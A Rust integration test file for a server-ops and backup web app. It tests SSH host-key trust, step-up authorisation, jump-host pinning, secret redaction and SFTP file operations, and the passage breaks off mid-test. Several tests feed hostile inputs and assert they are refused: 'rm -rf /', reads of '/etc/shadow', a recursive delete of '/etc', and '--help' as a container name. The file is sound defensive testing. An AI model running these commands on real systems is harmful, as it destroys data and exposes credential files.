//! Integration test suite: `server_ops_sftp`.

mod common;
use common::*;

#[tokio::test]
async fn test_trust_preapproves_only_the_exact_new_server_once() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};
    const TRUST: &str = "/api/host-keys/trust";
    const HEADER: &str = "X-MavltBackup-StepUp";
    let tmp = TempDir::new().unwrap();
    let (cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    let path = tmp.path().join("approval.toml");
    cfg.save_atomic(&path).unwrap();
    let (base, web, config, _, security) = spawn_test_web_server(
        path,
        cfg,
        db.clone(),
        secrets.clone(),
        verifier.clone(),
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let (port, ssh) = spawn_test_ssh_server(
        tmp.path().to_path_buf(),
        MockAuthPolicy {
            expected_user: "ops-admin".into(),
            expected_password: Some("only-in-draft".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        deterministic_ed25519(115),
        0,
    )
    .await;
    let sess = TestWebSession::login(&base, "direct-first", TEST_ADMIN_PWD).await;
    let host = "127.0.0.1";
    let probe: Value = sess
        .post("/api/host-keys/probe")
        .json(&json!({"host":host,"port":port}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let draft = json!({
        "id":"exact-draft", "name":"Office", "config_hash":"new", "inline_password":"only-in-draft",
        "ssh":{"host":host, "port":port, "username":"ops-admin", "auth_method":"password",
               "host_key_policy":"strict"}
    });
    let combined = json!({
        "host":host, "port":port, "expected_fingerprint":probe["fingerprint_sha256"], "approve_save":draft
    });
    let trust = || sess.post(TRUST).json(&combined);
    let save =
        |body: &Value, token: &str| sess.post("/api/servers").json(body).header(HEADER, token);
    let mut invalid = combined.clone();
    invalid["approve_save"]["config_hash"] = "stale".into();
    assert_eq!(
        sess.post(TRUST)
            .json(&invalid)
            .send()
            .await
            .unwrap()
            .status(),
        Http::CONFLICT
    );
    invalid = combined.clone();
    invalid["approve_save"]["ssh"]["host"] = "localhost".into();
    assert_eq!(
        sess.post(TRUST)
            .json(&invalid)
            .send()
            .await
            .unwrap()
            .status(),
        Http::BAD_REQUEST
    );
    invalid = combined.clone();
    invalid["approve_save"]["ssh"]["password_ref"] = "vault:ssh-pass".into();
    assert_eq!(
        sess.post(TRUST)
            .json(&invalid)
            .send()
            .await
            .unwrap()
            .status(),
        Http::FORBIDDEN
    );

    // A trust-only confirmation cannot mint a save grant. Changed drafts must
    // obtain a new confirmation even before the unauthenticated SSH re-probe.
    let mut ordinary = combined.clone();
    ordinary.as_object_mut().unwrap().remove("approve_save");
    let proof = sess
        .step_up_from_403(
            TEST_ADMIN_PWD,
            sess.post(TRUST).json(&ordinary).send().await.unwrap(),
        )
        .await;
    let refused = trust().header(HEADER, proof).send().await.unwrap();
    assert_eq!(refused.status(), Http::FORBIDDEN);
    let challenge: Value = refused.json().await.unwrap();
    assert_eq!(challenge["action"], "host_key.trust");
    assert!(challenge["error"].as_str().unwrap().contains("预授权"));
    assert!(!challenge.to_string().contains("only-in-draft"));
    let proof = sess
        .step_up_bound(
            TEST_ADMIN_PWD,
            "host_key.trust",
            challenge["target"].as_str().unwrap(),
            challenge["change_digest"].as_str(),
        )
        .await;
    invalid = combined.clone();
    invalid["approve_save"]["inline_password"] = "tampered".into();
    let altered = sess
        .post(TRUST)
        .json(&invalid)
        .header(HEADER, proof)
        .send()
        .await
        .unwrap();
    assert_eq!(altered.status(), Http::FORBIDDEN);
    invalid = combined.clone();
    invalid["expected_fingerprint"] = "SHA256:wrong".into();
    let mismatch = sess.confirmed(sess.post(TRUST).json(&invalid)).await;
    assert_eq!(mismatch.status(), Http::CONFLICT);
    assert!(!mismatch
        .text()
        .await
        .unwrap()
        .contains("save_step_up_token"));
    assert!(db.list_known_hosts().unwrap().is_empty());

    for mutation in ["inline", "rights", "remove", "change", "other-tab", "save"] {
        let accepted = sess.confirmed(trust()).await;
        assert_eq!(accepted.status(), Http::OK);
        let grant: Value = accepted.json().await.unwrap();
        assert_eq!(grant["fingerprint_sha256"], probe["fingerprint_sha256"]);
        assert!(!grant.to_string().contains("only-in-draft"));
        let token = grant["save_step_up_token"].as_str().unwrap();
        assert_eq!(grant["save_expires_in_secs"], 60);
        assert!(config.read().unwrap().servers.is_empty());
        assert!(secrets.list_vault_keys().unwrap().is_empty());
        let mut changed = draft.clone();
        match mutation {
            "inline" => changed["inline_password"] = "different".into(),
            "rights" => changed["capabilities"] = json!({"allow_file_write":true}),
            "remove" => {
                verifier.remove_host(host, port).unwrap();
            }
            "change" => {
                db.upsert_known_host(
                    host,
                    port,
                    probe["key_type"].as_str().unwrap(),
                    "dGVzdA==",
                    "SHA256:changed",
                )
                .unwrap();
            }
            "other-tab" => {
                let other = TestWebSession::login(&base, "direct-other", TEST_ADMIN_PWD).await;
                let denied = other
                    .post("/api/servers")
                    .json(&draft)
                    .header(HEADER, token)
                    .send()
                    .await
                    .unwrap();
                assert_eq!(denied.status(), Http::FORBIDDEN);
            }
            "save" => {
                assert_eq!(save(&draft, token).send().await.unwrap().status(), Http::OK);
                assert_eq!(
                    save(&draft, token).send().await.unwrap().status(),
                    Http::CONFLICT
                );
                assert_eq!(
                    sess.post(TRUST)
                        .json(&combined)
                        .send()
                        .await
                        .unwrap()
                        .status(),
                    Http::CONFLICT
                );
                break;
            }
            _ => unreachable!(),
        }
        assert_eq!(
            save(&changed, token).send().await.unwrap().status(),
            Http::FORBIDDEN
        );
        assert_eq!(
            save(&draft, token).send().await.unwrap().status(),
            Http::FORBIDDEN
        );
        if mutation == "change" {
            verifier.remove_host(host, port).unwrap();
        }
    }
    assert_eq!(config.read().unwrap().servers.len(), 1);
    assert_eq!(secrets.list_vault_keys().unwrap().len(), 1);

    // Stop in the SSH re-probe after the trust authorization has been consumed.
    // Cancelling the page must not pin the host or mint a follow-up token.
    let delayed = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let delayed_port = delayed.local_addr().unwrap().port();
    let mut pending = combined.clone();
    pending["port"] = delayed_port.into();
    pending["approve_save"]["id"] = "pending-draft".into();
    pending["approve_save"]["ssh"]["port"] = delayed_port.into();
    let proof = sess
        .step_up_from_403(
            TEST_ADMIN_PWD,
            sess.post(TRUST).json(&pending).send().await.unwrap(),
        )
        .await;
    let request = tokio::spawn(sess.post(TRUST).json(&pending).header(HEADER, proof).send());
    let (_socket, _) = tokio::time::timeout(Duration::from_secs(5), delayed.accept())
        .await
        .unwrap()
        .unwrap();
    security.revoke_all_sessions();
    let cancelled = tokio::time::timeout(Duration::from_secs(5), request)
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    assert_eq!(cancelled.status(), Http::UNAUTHORIZED);
    assert!(!cancelled
        .text()
        .await
        .unwrap()
        .contains("save_step_up_token"));
    assert!(db.get_known_hosts(host, delayed_port).unwrap().is_empty());
    assert_eq!(trust().send().await.unwrap().status(), Http::UNAUTHORIZED);
    web.abort();
    ssh.abort();
}

#[tokio::test]
async fn test_server_draft_jump_fingerprint_and_credential_isolation() {
    const DRAFT: &str = "/api/servers/test-ssh-draft";
    let tmp = TempDir::new().unwrap();
    let (cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    let path = tmp.path().join("ops.toml");
    cfg.save_atomic(&path).unwrap();
    let original = fs::read(&path).unwrap();
    let (base, web, config, _, _) = spawn_test_web_server(
        path.clone(),
        cfg,
        db.clone(),
        secrets.clone(),
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let mut ports = Vec::new();
    let mut services = vec![web];
    let mut counters = Vec::new();
    for (name, pwd, jump, seed) in [
        ("ops-test", "test-target-only", false, 91),
        ("ops-jump", "test-bastion-only", true, 92),
    ] {
        let root = tmp.path().join(name);
        fs::create_dir(&root).unwrap();
        let faults = SftpFaultConfig::default();
        counters.push(faults.auth_count.clone());
        let (port, service) = spawn_test_ssh_server_with_faults(
            root,
            MockAuthPolicy {
                expected_user: name.into(),
                expected_password: Some(pwd.into()),
                expected_pubkey_openssh: None,
                allow_direct_tcpip: jump,
            },
            deterministic_ed25519(seed),
            0,
            Arc::new(AtomicUsize::new(0)),
            faults,
        )
        .await;
        ports.push(port);
        services.push(service);
    }
    let sess = TestWebSession::login(&base, "draft-server-test", TEST_ADMIN_PWD).await;
    let mut draft = serde_json::json!({
        "id": "jump-test", "name": "Office", "config_hash": "new",
        "inline_password": "test-target-only", "jump_inline_password": "test-bastion-only",
        "ssh": {
            "host": "127.0.0.1", "port": ports[0], "username": "ops-test",
            "auth_method": "password", "host_key_policy": "tofu",
            "connect_timeout_secs": 12, "io_timeout_secs": 35,
            "jump_host": {
                "host": "127.0.0.1", "port": ports[1], "username": "ops-jump",
                "auth_method": "password", "host_key_policy": "tofu", "connect_timeout_secs": 9
            }
        }
    });
    let anonymous = sess
        .client
        .post(format!("{base}{DRAFT}"))
        .header("Origin", &base)
        .header("X-MavltBackup-Token", &sess.csrf)
        .header("X-MavltBackup-Page-Id", &sess.page_id)
        .json(&draft)
        .send()
        .await
        .unwrap();
    assert_eq!(anonymous.status(), reqwest::StatusCode::UNAUTHORIZED);

    for field in ["/ssh/username", "/ssh/jump_host/username"] {
        let mut root = draft.clone();
        *root.pointer_mut(field).unwrap() = "root".into();
        let response = sess.post(DRAFT).json(&root).send().await.unwrap();
        assert_eq!(response.status(), reqwest::StatusCode::FORBIDDEN);
    }
    let mut invalid = draft.clone();
    invalid["ssh"]["io_timeout_secs"] = 0.into();
    assert_eq!(
        sess.post(DRAFT)
            .json(&invalid)
            .send()
            .await
            .unwrap()
            .status(),
        reqwest::StatusCode::BAD_REQUEST
    );
    let mut backup = draft.clone();
    backup["inline_password"] = serde_json::Value::Null;
    backup["ssh"]["password_ref"] = "vault:ssh-pass".into();
    assert_eq!(
        sess.post(DRAFT)
            .json(&backup)
            .send()
            .await
            .unwrap()
            .status(),
        reqwest::StatusCode::FORBIDDEN
    );

    // Explicit target strictness cannot mask an unknown TOFU jump host on save.
    let mut unknown_jump = draft.clone();
    unknown_jump["ssh"]["host_key_policy"] = "strict".into();
    let blocked = sess
        .post("/api/servers")
        .json(&unknown_jump)
        .send()
        .await
        .unwrap();
    assert_eq!(blocked.status(), reqwest::StatusCode::FORBIDDEN);
    let blocked: serde_json::Value = blocked.json().await.unwrap();
    assert_eq!(blocked["code"], "strict_required");

    let tested = sess.post(DRAFT).json(&draft).send().await.unwrap();
    assert_eq!(tested.status(), reqwest::StatusCode::CONFLICT);
    let result: serde_json::Value = tested.json().await.unwrap();
    assert_eq!(result["via_jump_host"], format!("127.0.0.1:{}", ports[1]));
    assert_eq!(result["untrusted_role"], "jump");
    assert_eq!(result["pending_confirm"], true);
    assert_eq!(result["steps"][2]["status"], "pending_confirm");
    assert_eq!(result["steps"][3]["status"], "not_run");
    let auth_count = |index: usize| counters[index].load(Ordering::SeqCst);
    assert_eq!((auth_count(1), auth_count(0)), (0, 0));
    let mut fingerprint = result["untrusted_host_key"]["fingerprint_sha256"].clone();
    assert!(fingerprint.as_str().unwrap().starts_with("SHA256:"));
    assert!(!result.to_string().contains("test-target-only"));
    assert!(db.list_known_hosts().unwrap().is_empty());
    assert!(!tmp.path().join("known_hosts").exists());
    assert!(config.read().unwrap().servers.is_empty());
    assert_eq!(fs::read(&path).unwrap(), original);
    assert!(secrets.list_vault_keys().unwrap().is_empty());

    // A combined approval cannot bypass independent trust of the bastion.
    let untrusted_jump = sess
        .post("/api/host-keys/trust")
        .json(&serde_json::json!({
            "host": "127.0.0.1", "port": ports[0], "via": draft,
            "expected_fingerprint": fingerprint, "approve_save": draft
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(untrusted_jump.status(), reqwest::StatusCode::FORBIDDEN);
    assert!(!untrusted_jump
        .text()
        .await
        .unwrap()
        .contains("step_up_required"));
    assert_eq!((auth_count(1), auth_count(0)), (0, 0));

    // Pin the bastion first, then inspect the target through it with no target login.
    let mut save_proof = None;
    for index in [1, 0] {
        let mut request = serde_json::json!({ "host": "127.0.0.1", "port": ports[index] });
        if index == 0 {
            draft["ssh"]["host_key_policy"] = "strict".into();
            let pending = sess.post(DRAFT).json(&draft).send().await.unwrap();
            assert_eq!(pending.status(), reqwest::StatusCode::CONFLICT);
            let pending: serde_json::Value = pending.json().await.unwrap();
            assert_eq!(pending["untrusted_role"], "target");
            assert_eq!(pending["steps"][3]["status"], "success");
            assert_eq!(pending["steps"][5]["status"], "pending_confirm");
            assert_eq!(pending["steps"][6]["status"], "not_run");
            assert_eq!((auth_count(1), auth_count(0)), (1, 0));
            fingerprint = pending["untrusted_host_key"]["fingerprint_sha256"].clone();
            let mut via = draft.clone();
            via.as_object_mut().unwrap().remove("inline_password");
            request["via"] = via;
        }
        let resp = sess
            .post("/api/host-keys/probe")
            .json(&request)
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::OK);
        let info: serde_json::Value = resp.json().await.unwrap();
        assert_eq!(info["fingerprint_sha256"], fingerprint);
        assert_eq!(auth_count(0), 0);
        request["expected_fingerprint"] = info["fingerprint_sha256"].clone();
        if index == 0 {
            request["approve_save"] = draft.clone();
            let mut altered = request.clone();
            altered["via"]["jump_inline_password"] = "different".into();
            assert_eq!(
                sess.post("/api/host-keys/trust")
                    .json(&altered)
                    .send()
                    .await
                    .unwrap()
                    .status(),
                reqwest::StatusCode::BAD_REQUEST
            );
        }
        let required = sess
            .post("/api/host-keys/trust")
            .json(&request)
            .send()
            .await
            .unwrap();
        let proof = sess.step_up_from_403(TEST_ADMIN_PWD, required).await;
        let trusted = sess
            .post("/api/host-keys/trust")
            .header("X-MavltBackup-StepUp", proof)
            .json(&request)
            .send()
            .await
            .unwrap();
        assert_eq!(trusted.status(), reqwest::StatusCode::OK);
        let response: serde_json::Value = trusted.json().await.unwrap();
        if index == 0 {
            save_proof = Some(response["save_step_up_token"].as_str().unwrap().to_owned());
            assert_eq!(response["save_expires_in_secs"], 60);
        } else {
            assert!(response.get("save_step_up_token").is_none());
        }
        assert_eq!(auth_count(0), 0);
        assert_eq!(auth_count(1), if index == 1 { 0 } else { 3 });
        draft["ssh"]["jump_host"]["host_key_policy"] = "strict".into();
    }
    let success = sess.post(DRAFT).json(&draft).send().await.unwrap();
    assert_eq!(success.status(), reqwest::StatusCode::OK);
    let success: serde_json::Value = success.json().await.unwrap();
    assert_eq!(success["host_key"]["fingerprint_sha256"], fingerprint);
    assert_eq!(success["steps"].as_array().unwrap().len(), 9);
    for step in success["steps"].as_array().unwrap() {
        assert_eq!(step["status"], "success");
        assert!(step["duration_ms"].is_u64());
    }
    assert_eq!((auth_count(1), auth_count(0)), (4, 1));
    let proof = save_proof.unwrap();
    assert!(secrets.list_vault_keys().unwrap().is_empty());
    let saved = sess
        .post("/api/servers")
        .header("X-MavltBackup-StepUp", proof)
        .json(&draft)
        .send()
        .await
        .unwrap();
    assert_eq!(saved.status(), reqwest::StatusCode::OK);
    assert_eq!(
        sess.post("/api/servers")
            .json(&draft)
            .send()
            .await
            .unwrap()
            .status(),
        reqwest::StatusCode::CONFLICT
    );
    let persisted = fs::read_to_string(&path).unwrap();
    assert!(!persisted.contains("test-target-only") && !persisted.contains("test-bastion-only"));
    let saved = config.read().unwrap().servers[0].clone();
    assert_eq!(saved.capabilities, ServerCapabilities::default());
    assert_eq!(saved.ssh.connect_timeout_secs, 12);
    assert_eq!(saved.ssh.io_timeout_secs, 35);
    let jump = saved.ssh.jump_host.as_deref().unwrap();
    assert_eq!(jump.connect_timeout_secs, 9);
    for (reference, port) in [
        (&saved.ssh.password_ref, ports[0]),
        (&jump.password_ref, ports[1]),
    ] {
        let name = reference.as_ref().unwrap().strip_prefix("vault:").unwrap();
        let binding = db.get_secret_binding(name).unwrap().unwrap();
        assert_eq!(binding.purpose, "ops");
        assert_eq!(binding.allowed_hosts, [format!("127.0.0.1:{port}")]);
    }
    let mut edit = serde_json::to_value(&saved).unwrap();
    edit["config_hash"] = mavltbackup::config::server_config_hash(&saved).into();
    assert_eq!(
        sess.post(DRAFT).json(&edit).send().await.unwrap().status(),
        reqwest::StatusCode::OK
    );
    for handle in services {
        handle.abort();
    }
}

// ---------------------------------------------------------------------------
// Test 12: Server Ops Management (CRUD, Metrics, Safe Diagnose) & Visual SFTP File Manager E2E
// ---------------------------------------------------------------------------
#[tokio::test]
async fn test_server_ops_and_visual_sftp_file_manager_end_to_end() {
    let tmp = TempDir::new().unwrap();
    let remote_root = tmp.path().join("remote");
    fs::create_dir_all(&remote_root).unwrap();

    let (ssh_port, ssh_srv) = spawn_test_ssh_server(
        remote_root.clone(),
        MockAuthPolicy {
            expected_user: "ops".into(),
            expected_password: Some("ops-secret".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        deterministic_ed25519(21),
        0,
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    cfg.security.allow_remote_exec = true;
    secrets
        .set("ops-srv-pass", &SecretString::new("ops-secret"), true)
        .unwrap();
    db.upsert_secret_binding("ops-srv-pass", "ops", &[])
        .unwrap();

    // Explicitly pin the loopback fixture before saving a strict managed server.
    let key = mavltbackup::ssh::client::probe_host_key("127.0.0.1", ssh_port, 5, &verifier)
        .await
        .unwrap();
    verifier
        .record_trusted(
            &key.host,
            key.port,
            &key.key_type,
            &key.public_key_b64,
            &key.fingerprint_sha256,
        )
        .unwrap();

    cfg.security.step_up_on_file_upload = true;
    cfg.security.step_up_on_file_write = true;
    let cfg_path = tmp.path().join("ops_cfg.toml");
    cfg.save_atomic(&cfg_path).unwrap();
    let (base, web_srv, _, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;

    let raw_client = reqwest::Client::new();

    // 1. Embedded frontend assets for Servers & File Manager views serve 200 OK
    for asset in [
        "/assets/js/views/servers.js",
        "/assets/js/views/server_wizard.js",
        "/assets/js/views/files.js",
    ] {
        let r = raw_client
            .get(format!("{base}{asset}"))
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), reqwest::StatusCode::OK, "missing asset {asset}");
    }

    let sess = TestWebSession::login(&base, "page-test-12", TEST_ADMIN_PWD).await;

    // 2. Create managed server via POST /api/servers with explicit least-privilege capabilities (requires step-up!)
    let srv_payload = serde_json::json!({
        "id": "prod-ops-01",
        "config_hash": "new",
        "name": "Production Ops Node",
        "group": "Prod",
        "tags": ["Docker", "Linux"],
        "default_path": "/",
        "ssh": {
            "host": "127.0.0.1",
            "port": ssh_port,
            "username": "ops",
            "auth_method": "password",
            "password_ref": "vault:ops-srv-pass",
            "host_key_policy": "strict"
        },
        "capabilities": {
            "allow_diagnostics": true,
            "allow_file_write": true,
            "allow_file_delete": true,
            "allow_remote_exec": true,
            "allowed_paths": []
        }
    });
    let pre_srv = sess
        .post("/api/servers")
        .json(&srv_payload)
        .send()
        .await
        .unwrap();
    let initial = sess
        .grant_for_challenge(
            pre_srv,
            serde_json::json!({
                "method": "password", "password": TEST_ADMIN_PWD, "remember_session": true
            }),
        )
        .await;
    let step_caps = initial["step_up_token"].as_str().unwrap();
    let reuse = serde_json::json!({"method": "session", "session_proof": initial["session_proof"]});
    let save_r = sess
        .post("/api/servers")
        .header("X-MavltBackup-StepUp", step_caps)
        .json(&srv_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(save_r.status(), reqwest::StatusCode::OK);

    // 3. List servers returns managed server
    let list_r: serde_json::Value = sess
        .get("/api/servers")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(list_r.as_array().unwrap().len(), 1);
    assert_eq!(list_r[0]["id"], "prod-ops-01");
    assert_eq!(list_r[0]["source"], "managed");

    // 4. Test connection & collect real-time metrics
    let metrics_r: serde_json::Value = sess
        .post("/api/servers/prod-ops-01/metrics")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(metrics_r["hostname"], "test-ops-node");
    assert_eq!(metrics_r["cpu_cores"], 4);
    assert_eq!(metrics_r["mem_total_mb"], 8000);
    assert_eq!(metrics_r["docker_running"], 1);
    assert_eq!(metrics_r["disks"][0]["use_pct"], 50);

    // 5. Preset diagnostic succeeds; dangerous custom command is blocked by exec_guard (403)
    let diag_ok: serde_json::Value = sess
        .post("/api/servers/prod-ops-01/diagnose")
        .json(&serde_json::json!({ "action": "docker_ps" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(diag_ok["exit_code"], 0);
    assert!(diag_ok["stdout"].as_str().unwrap().contains("app-web"));

    let diag_blocked = sess
        .post("/api/servers/prod-ops-01/diagnose")
        .json(&serde_json::json!({ "action": "custom", "custom_cmd": "rm -rf /" }))
        .send()
        .await
        .unwrap();
    assert_eq!(diag_blocked.status(), reqwest::StatusCode::FORBIDDEN);

    // 6. Visual SFTP File Manager E2E: mkdir -> write -> list -> read -> chmod -> rename -> upload -> download -> run-script -> guard -> delete
    let mkdir_r = sess
        .post("/api/files/mkdir")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "parent_path": "/", "name": "ops_demo" }))
        .send()
        .await
        .unwrap();
    assert_eq!(mkdir_r.status(), reqwest::StatusCode::OK);

    let write_r = sess
        .confirmed(sess.post("/api/files/write").json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "path": "/ops_demo/hello.sh",
            "content": "#!/bin/bash\necho hello-mavlt\n",
            "make_executable": true
        })))
        .await;
    assert_eq!(write_r.status(), reqwest::StatusCode::OK);

    let read_r: serde_json::Value = sess
        .post("/api/files/read")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo/hello.sh" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(read_r["content"].as_str().unwrap().contains("hello-mavlt"));
    assert_eq!(read_r["is_binary"], false);

    let chmod_r: serde_json::Value = sess.confirmed(sess
        .post("/api/files/chmod")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo/hello.sh", "mode": "0750" }))
    ).await
        .json()
        .await
        .unwrap();
    assert_eq!(chmod_r["mode_octal"], "0750");

    let rename_r = sess
        .post("/api/files/rename")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "old_path": "/ops_demo/hello.sh",
            "new_path": "/ops_demo/run_backup.sh"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(rename_r.status(), reqwest::StatusCode::OK);

    // Upload raw bytes via /api/files/upload and stream back via /api/files/download
    let payload_bytes = b"binary-payload-\x00\x01\x02-mavltbackup";
    let upload_url =
        "/api/files/upload?server_id=prod-ops-01&dir=%2Fops_demo&filename=uploaded.bin";
    let upload = || sess.post(upload_url).body(payload_bytes.to_vec());
    let grant = sess
        .grant_for_challenge(upload().send().await.unwrap(), reuse.clone())
        .await;
    assert_eq!(grant["action"], "files.upload");
    assert!(grant.get("session_proof").is_none());
    let token = grant["step_up_token"].as_str().unwrap();
    let approved = || upload().header("X-MavltBackup-StepUp", token);
    let up_r: serde_json::Value = approved().send().await.unwrap().json().await.unwrap();
    assert_eq!(up_r["size"], payload_bytes.len());
    assert_eq!(
        approved().send().await.unwrap().status(),
        reqwest::StatusCode::FORBIDDEN
    );

    // B6: a same-sized substitution cannot reuse a grant. A false declared
    // length cannot cause an already committed destination to be deleted.
    let challenge = sess.post(upload_url).body("safe").send().await.unwrap();
    let next = sess.grant_for_challenge(challenge, reuse).await;
    let proof = next["step_up_token"].as_str().unwrap();
    assert_ne!(proof, token);
    for content in ["edit", "safe"] {
        let denied = sess
            .post(upload_url)
            .header("X-MavltBackup-StepUp", proof)
            .body(content)
            .send()
            .await
            .unwrap();
        assert_eq!(denied.status(), reqwest::StatusCode::FORBIDDEN);
    }
    let bad_size = sess
        .post(&format!("{upload_url}&size=3"))
        .body("safe")
        .send()
        .await
        .unwrap();
    assert_eq!(bad_size.status(), reqwest::StatusCode::BAD_REQUEST);

    let dl_bytes = sess
        .post("/api/files/download")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo/uploaded.bin" }))
        .send()
        .await
        .unwrap()
        .bytes()
        .await
        .unwrap();
    assert_eq!(dl_bytes.as_ref(), payload_bytes);

    // Binary detection on read_text_file
    let read_bin: serde_json::Value = sess
        .post("/api/files/read")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo/uploaded.bin" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(read_bin["is_binary"], true);

    // Execute remote .sh script and verify password redaction in stdout
    let exec_r: serde_json::Value = sess
        .confirmed(sess.post("/api/files/run-script").json(
            &serde_json::json!({ "server_id": "prod-ops-01", "path": "/ops_demo/run_backup.sh" }),
        ))
        .await
        .json()
        .await
        .unwrap();
    assert_eq!(exec_r["exit_code"], 0);
    assert!(exec_r["stdout"].as_str().unwrap().contains("-p[REDACTED]"));
    assert!(!exec_r["stdout"].as_str().unwrap().contains("Secret123"));

    // Destructive path guard must block deleting critical system directory /etc
    let bad_del = sess
        .post("/api/files/delete")
        .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/etc", "recursive": true }))
        .send()
        .await
        .unwrap();
    assert_eq!(bad_del.status(), reqwest::StatusCode::FORBIDDEN);

    // Sensitive OS credential read/tail/download guard must block /etc/shadow (403 Forbidden)
    for ep in ["/api/files/read", "/api/files/tail", "/api/files/download"] {
        let r = sess
            .post(ep)
            .json(&serde_json::json!({ "server_id": "prod-ops-01", "path": "/etc/shadow" }))
            .send()
            .await
            .unwrap();
        assert_eq!(
            r.status(),
            reqwest::StatusCode::FORBIDDEN,
            "expected 403 on {ep}"
        );
    }

    // Verify SSH/SFTP session pool reused the live connection
    let ov1: serde_json::Value = sess
        .get("/api/overview")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        ov1["ssh_pool_active"], 1,
        "expected 1 live pooled SSH session"
    );

    // Streaming nested folder upload (auto-creates intermediate remote subdirs)
    let nested_up: serde_json::Value = sess.confirmed(sess
        .post("/api/files/upload?server_id=prod-ops-01&dir=%2Fops_demo&filename=nested%2Fdeep.txt")
        .body("nested-content".as_bytes().to_vec())
    ).await
        .json()
        .await
        .unwrap();
    assert_eq!(nested_up["path"], "/ops_demo/nested/deep.txt");

    // Server-side Move (Windows Explorer Cut + Paste)
    let mv_r: serde_json::Value = sess
        .post("/api/files/move")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "sources": ["/ops_demo/nested/deep.txt"],
            "dest_dir": "/ops_demo"
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(mv_r["succeeded"], serde_json::json!(["/ops_demo/deep.txt"]));

    // Properties inspector (/api/files/stat)
    let stat_r: serde_json::Value = sess
        .post("/api/files/stat")
        .json(&serde_json::json!({
            "server_id": "prod-ops-01",
            "path": "/ops_demo/deep.txt",
            "compute_extra": false
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(stat_r["is_file"], true);
    assert_eq!(stat_r["size"], 14);

    // Docker container logs endpoint: valid container returns redacted output; invalid name returns 400
    let dlogs_ok: serde_json::Value = sess
        .post("/api/servers/prod-ops-01/docker-logs")
        .json(&serde_json::json!({ "container": "app-web", "lines": 100 }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(dlogs_ok["exit_code"], 0);
    assert!(dlogs_ok["output"].as_str().unwrap().contains("[REDACTED]"));
    assert!(!dlogs_ok["output"]
        .as_str()
        .unwrap()
        .contains("DockerSecret99"));

    let dlogs_bad = sess
        .post("/api/servers/prod-ops-01/docker-logs")
        .json(&serde_json::json!({ "container": "--help", "lines": 50 }))
        .send()
        .await
        .unwrap();
    assert_eq!(dlogs_bad.status(), reqwest::StatusCode::BAD_REQUEST);

    // Server Log Center: auto-discover sources + unified journal/file/security check
    let lsrc: serde_json::Value = sess
        .post("/api/servers/prod-ops-01/log-sources")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(lsrc["has_journalctl"], true);
    assert_eq!(lsrc["services"].as_array().unwrap().len(), 2);
    assert_eq!(lsrc["files"].as_array().unwrap().len(), 2);

    let jlog: serde_json::Value = sess
        .post("/api/servers/prod-ops-01/logs")
        .json(&serde_json::json!({
            "kind": "journal",
            "target": "nginx",
            "lines": 100,
            "level": "error"
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(jlog["exit_code"], 0);
    assert!(jlog["content"].as_str().unwrap().contains("[REDACTED]"));
    assert!(!jlog["content"].as_str().unwrap().contains("LogSecret77"));

    let bad_file_log = sess
        .post("/api/servers/prod-ops-01/logs")
        .json(&serde_json::json!({ "kind": "file", "target": "/etc/shadow", "lines": 50 }))
        .send()
        .await
        .unwrap();
    assert_eq!(bad_file_log.status(), reqwest::StatusCode::FORBIDDEN);

    // Server Log Center time-range download: valid range succeeds with redacted body & headers
    let dl_ok = sess
        .post("/api/servers/prod-ops-01/logs/download")
        .json(&serde_json::json!({
            "kind": "journal",
            "target": "nginx",
            "level": "error",
            "since": "2026-12-19 15:00:00",
            "until": "2026-12-19 17:00:00"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(dl_ok.status(), reqwest::StatusCode::OK);
    let cd = dl_ok
        .headers()
        .get(reqwest::header::CONTENT_DISPOSITION)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    assert!(
        cd.contains("attachment; filename=\"nginx_20261219-150000_20261219-170000.log\""),
        "cd={cd}"
    );
    assert_eq!(
        dl_ok
            .headers()
            .get("x-mavltbackup-lines")
            .and_then(|v| v.to_str().ok()),
        Some("1")
    );
    let dl_body = dl_ok.text().await.unwrap();
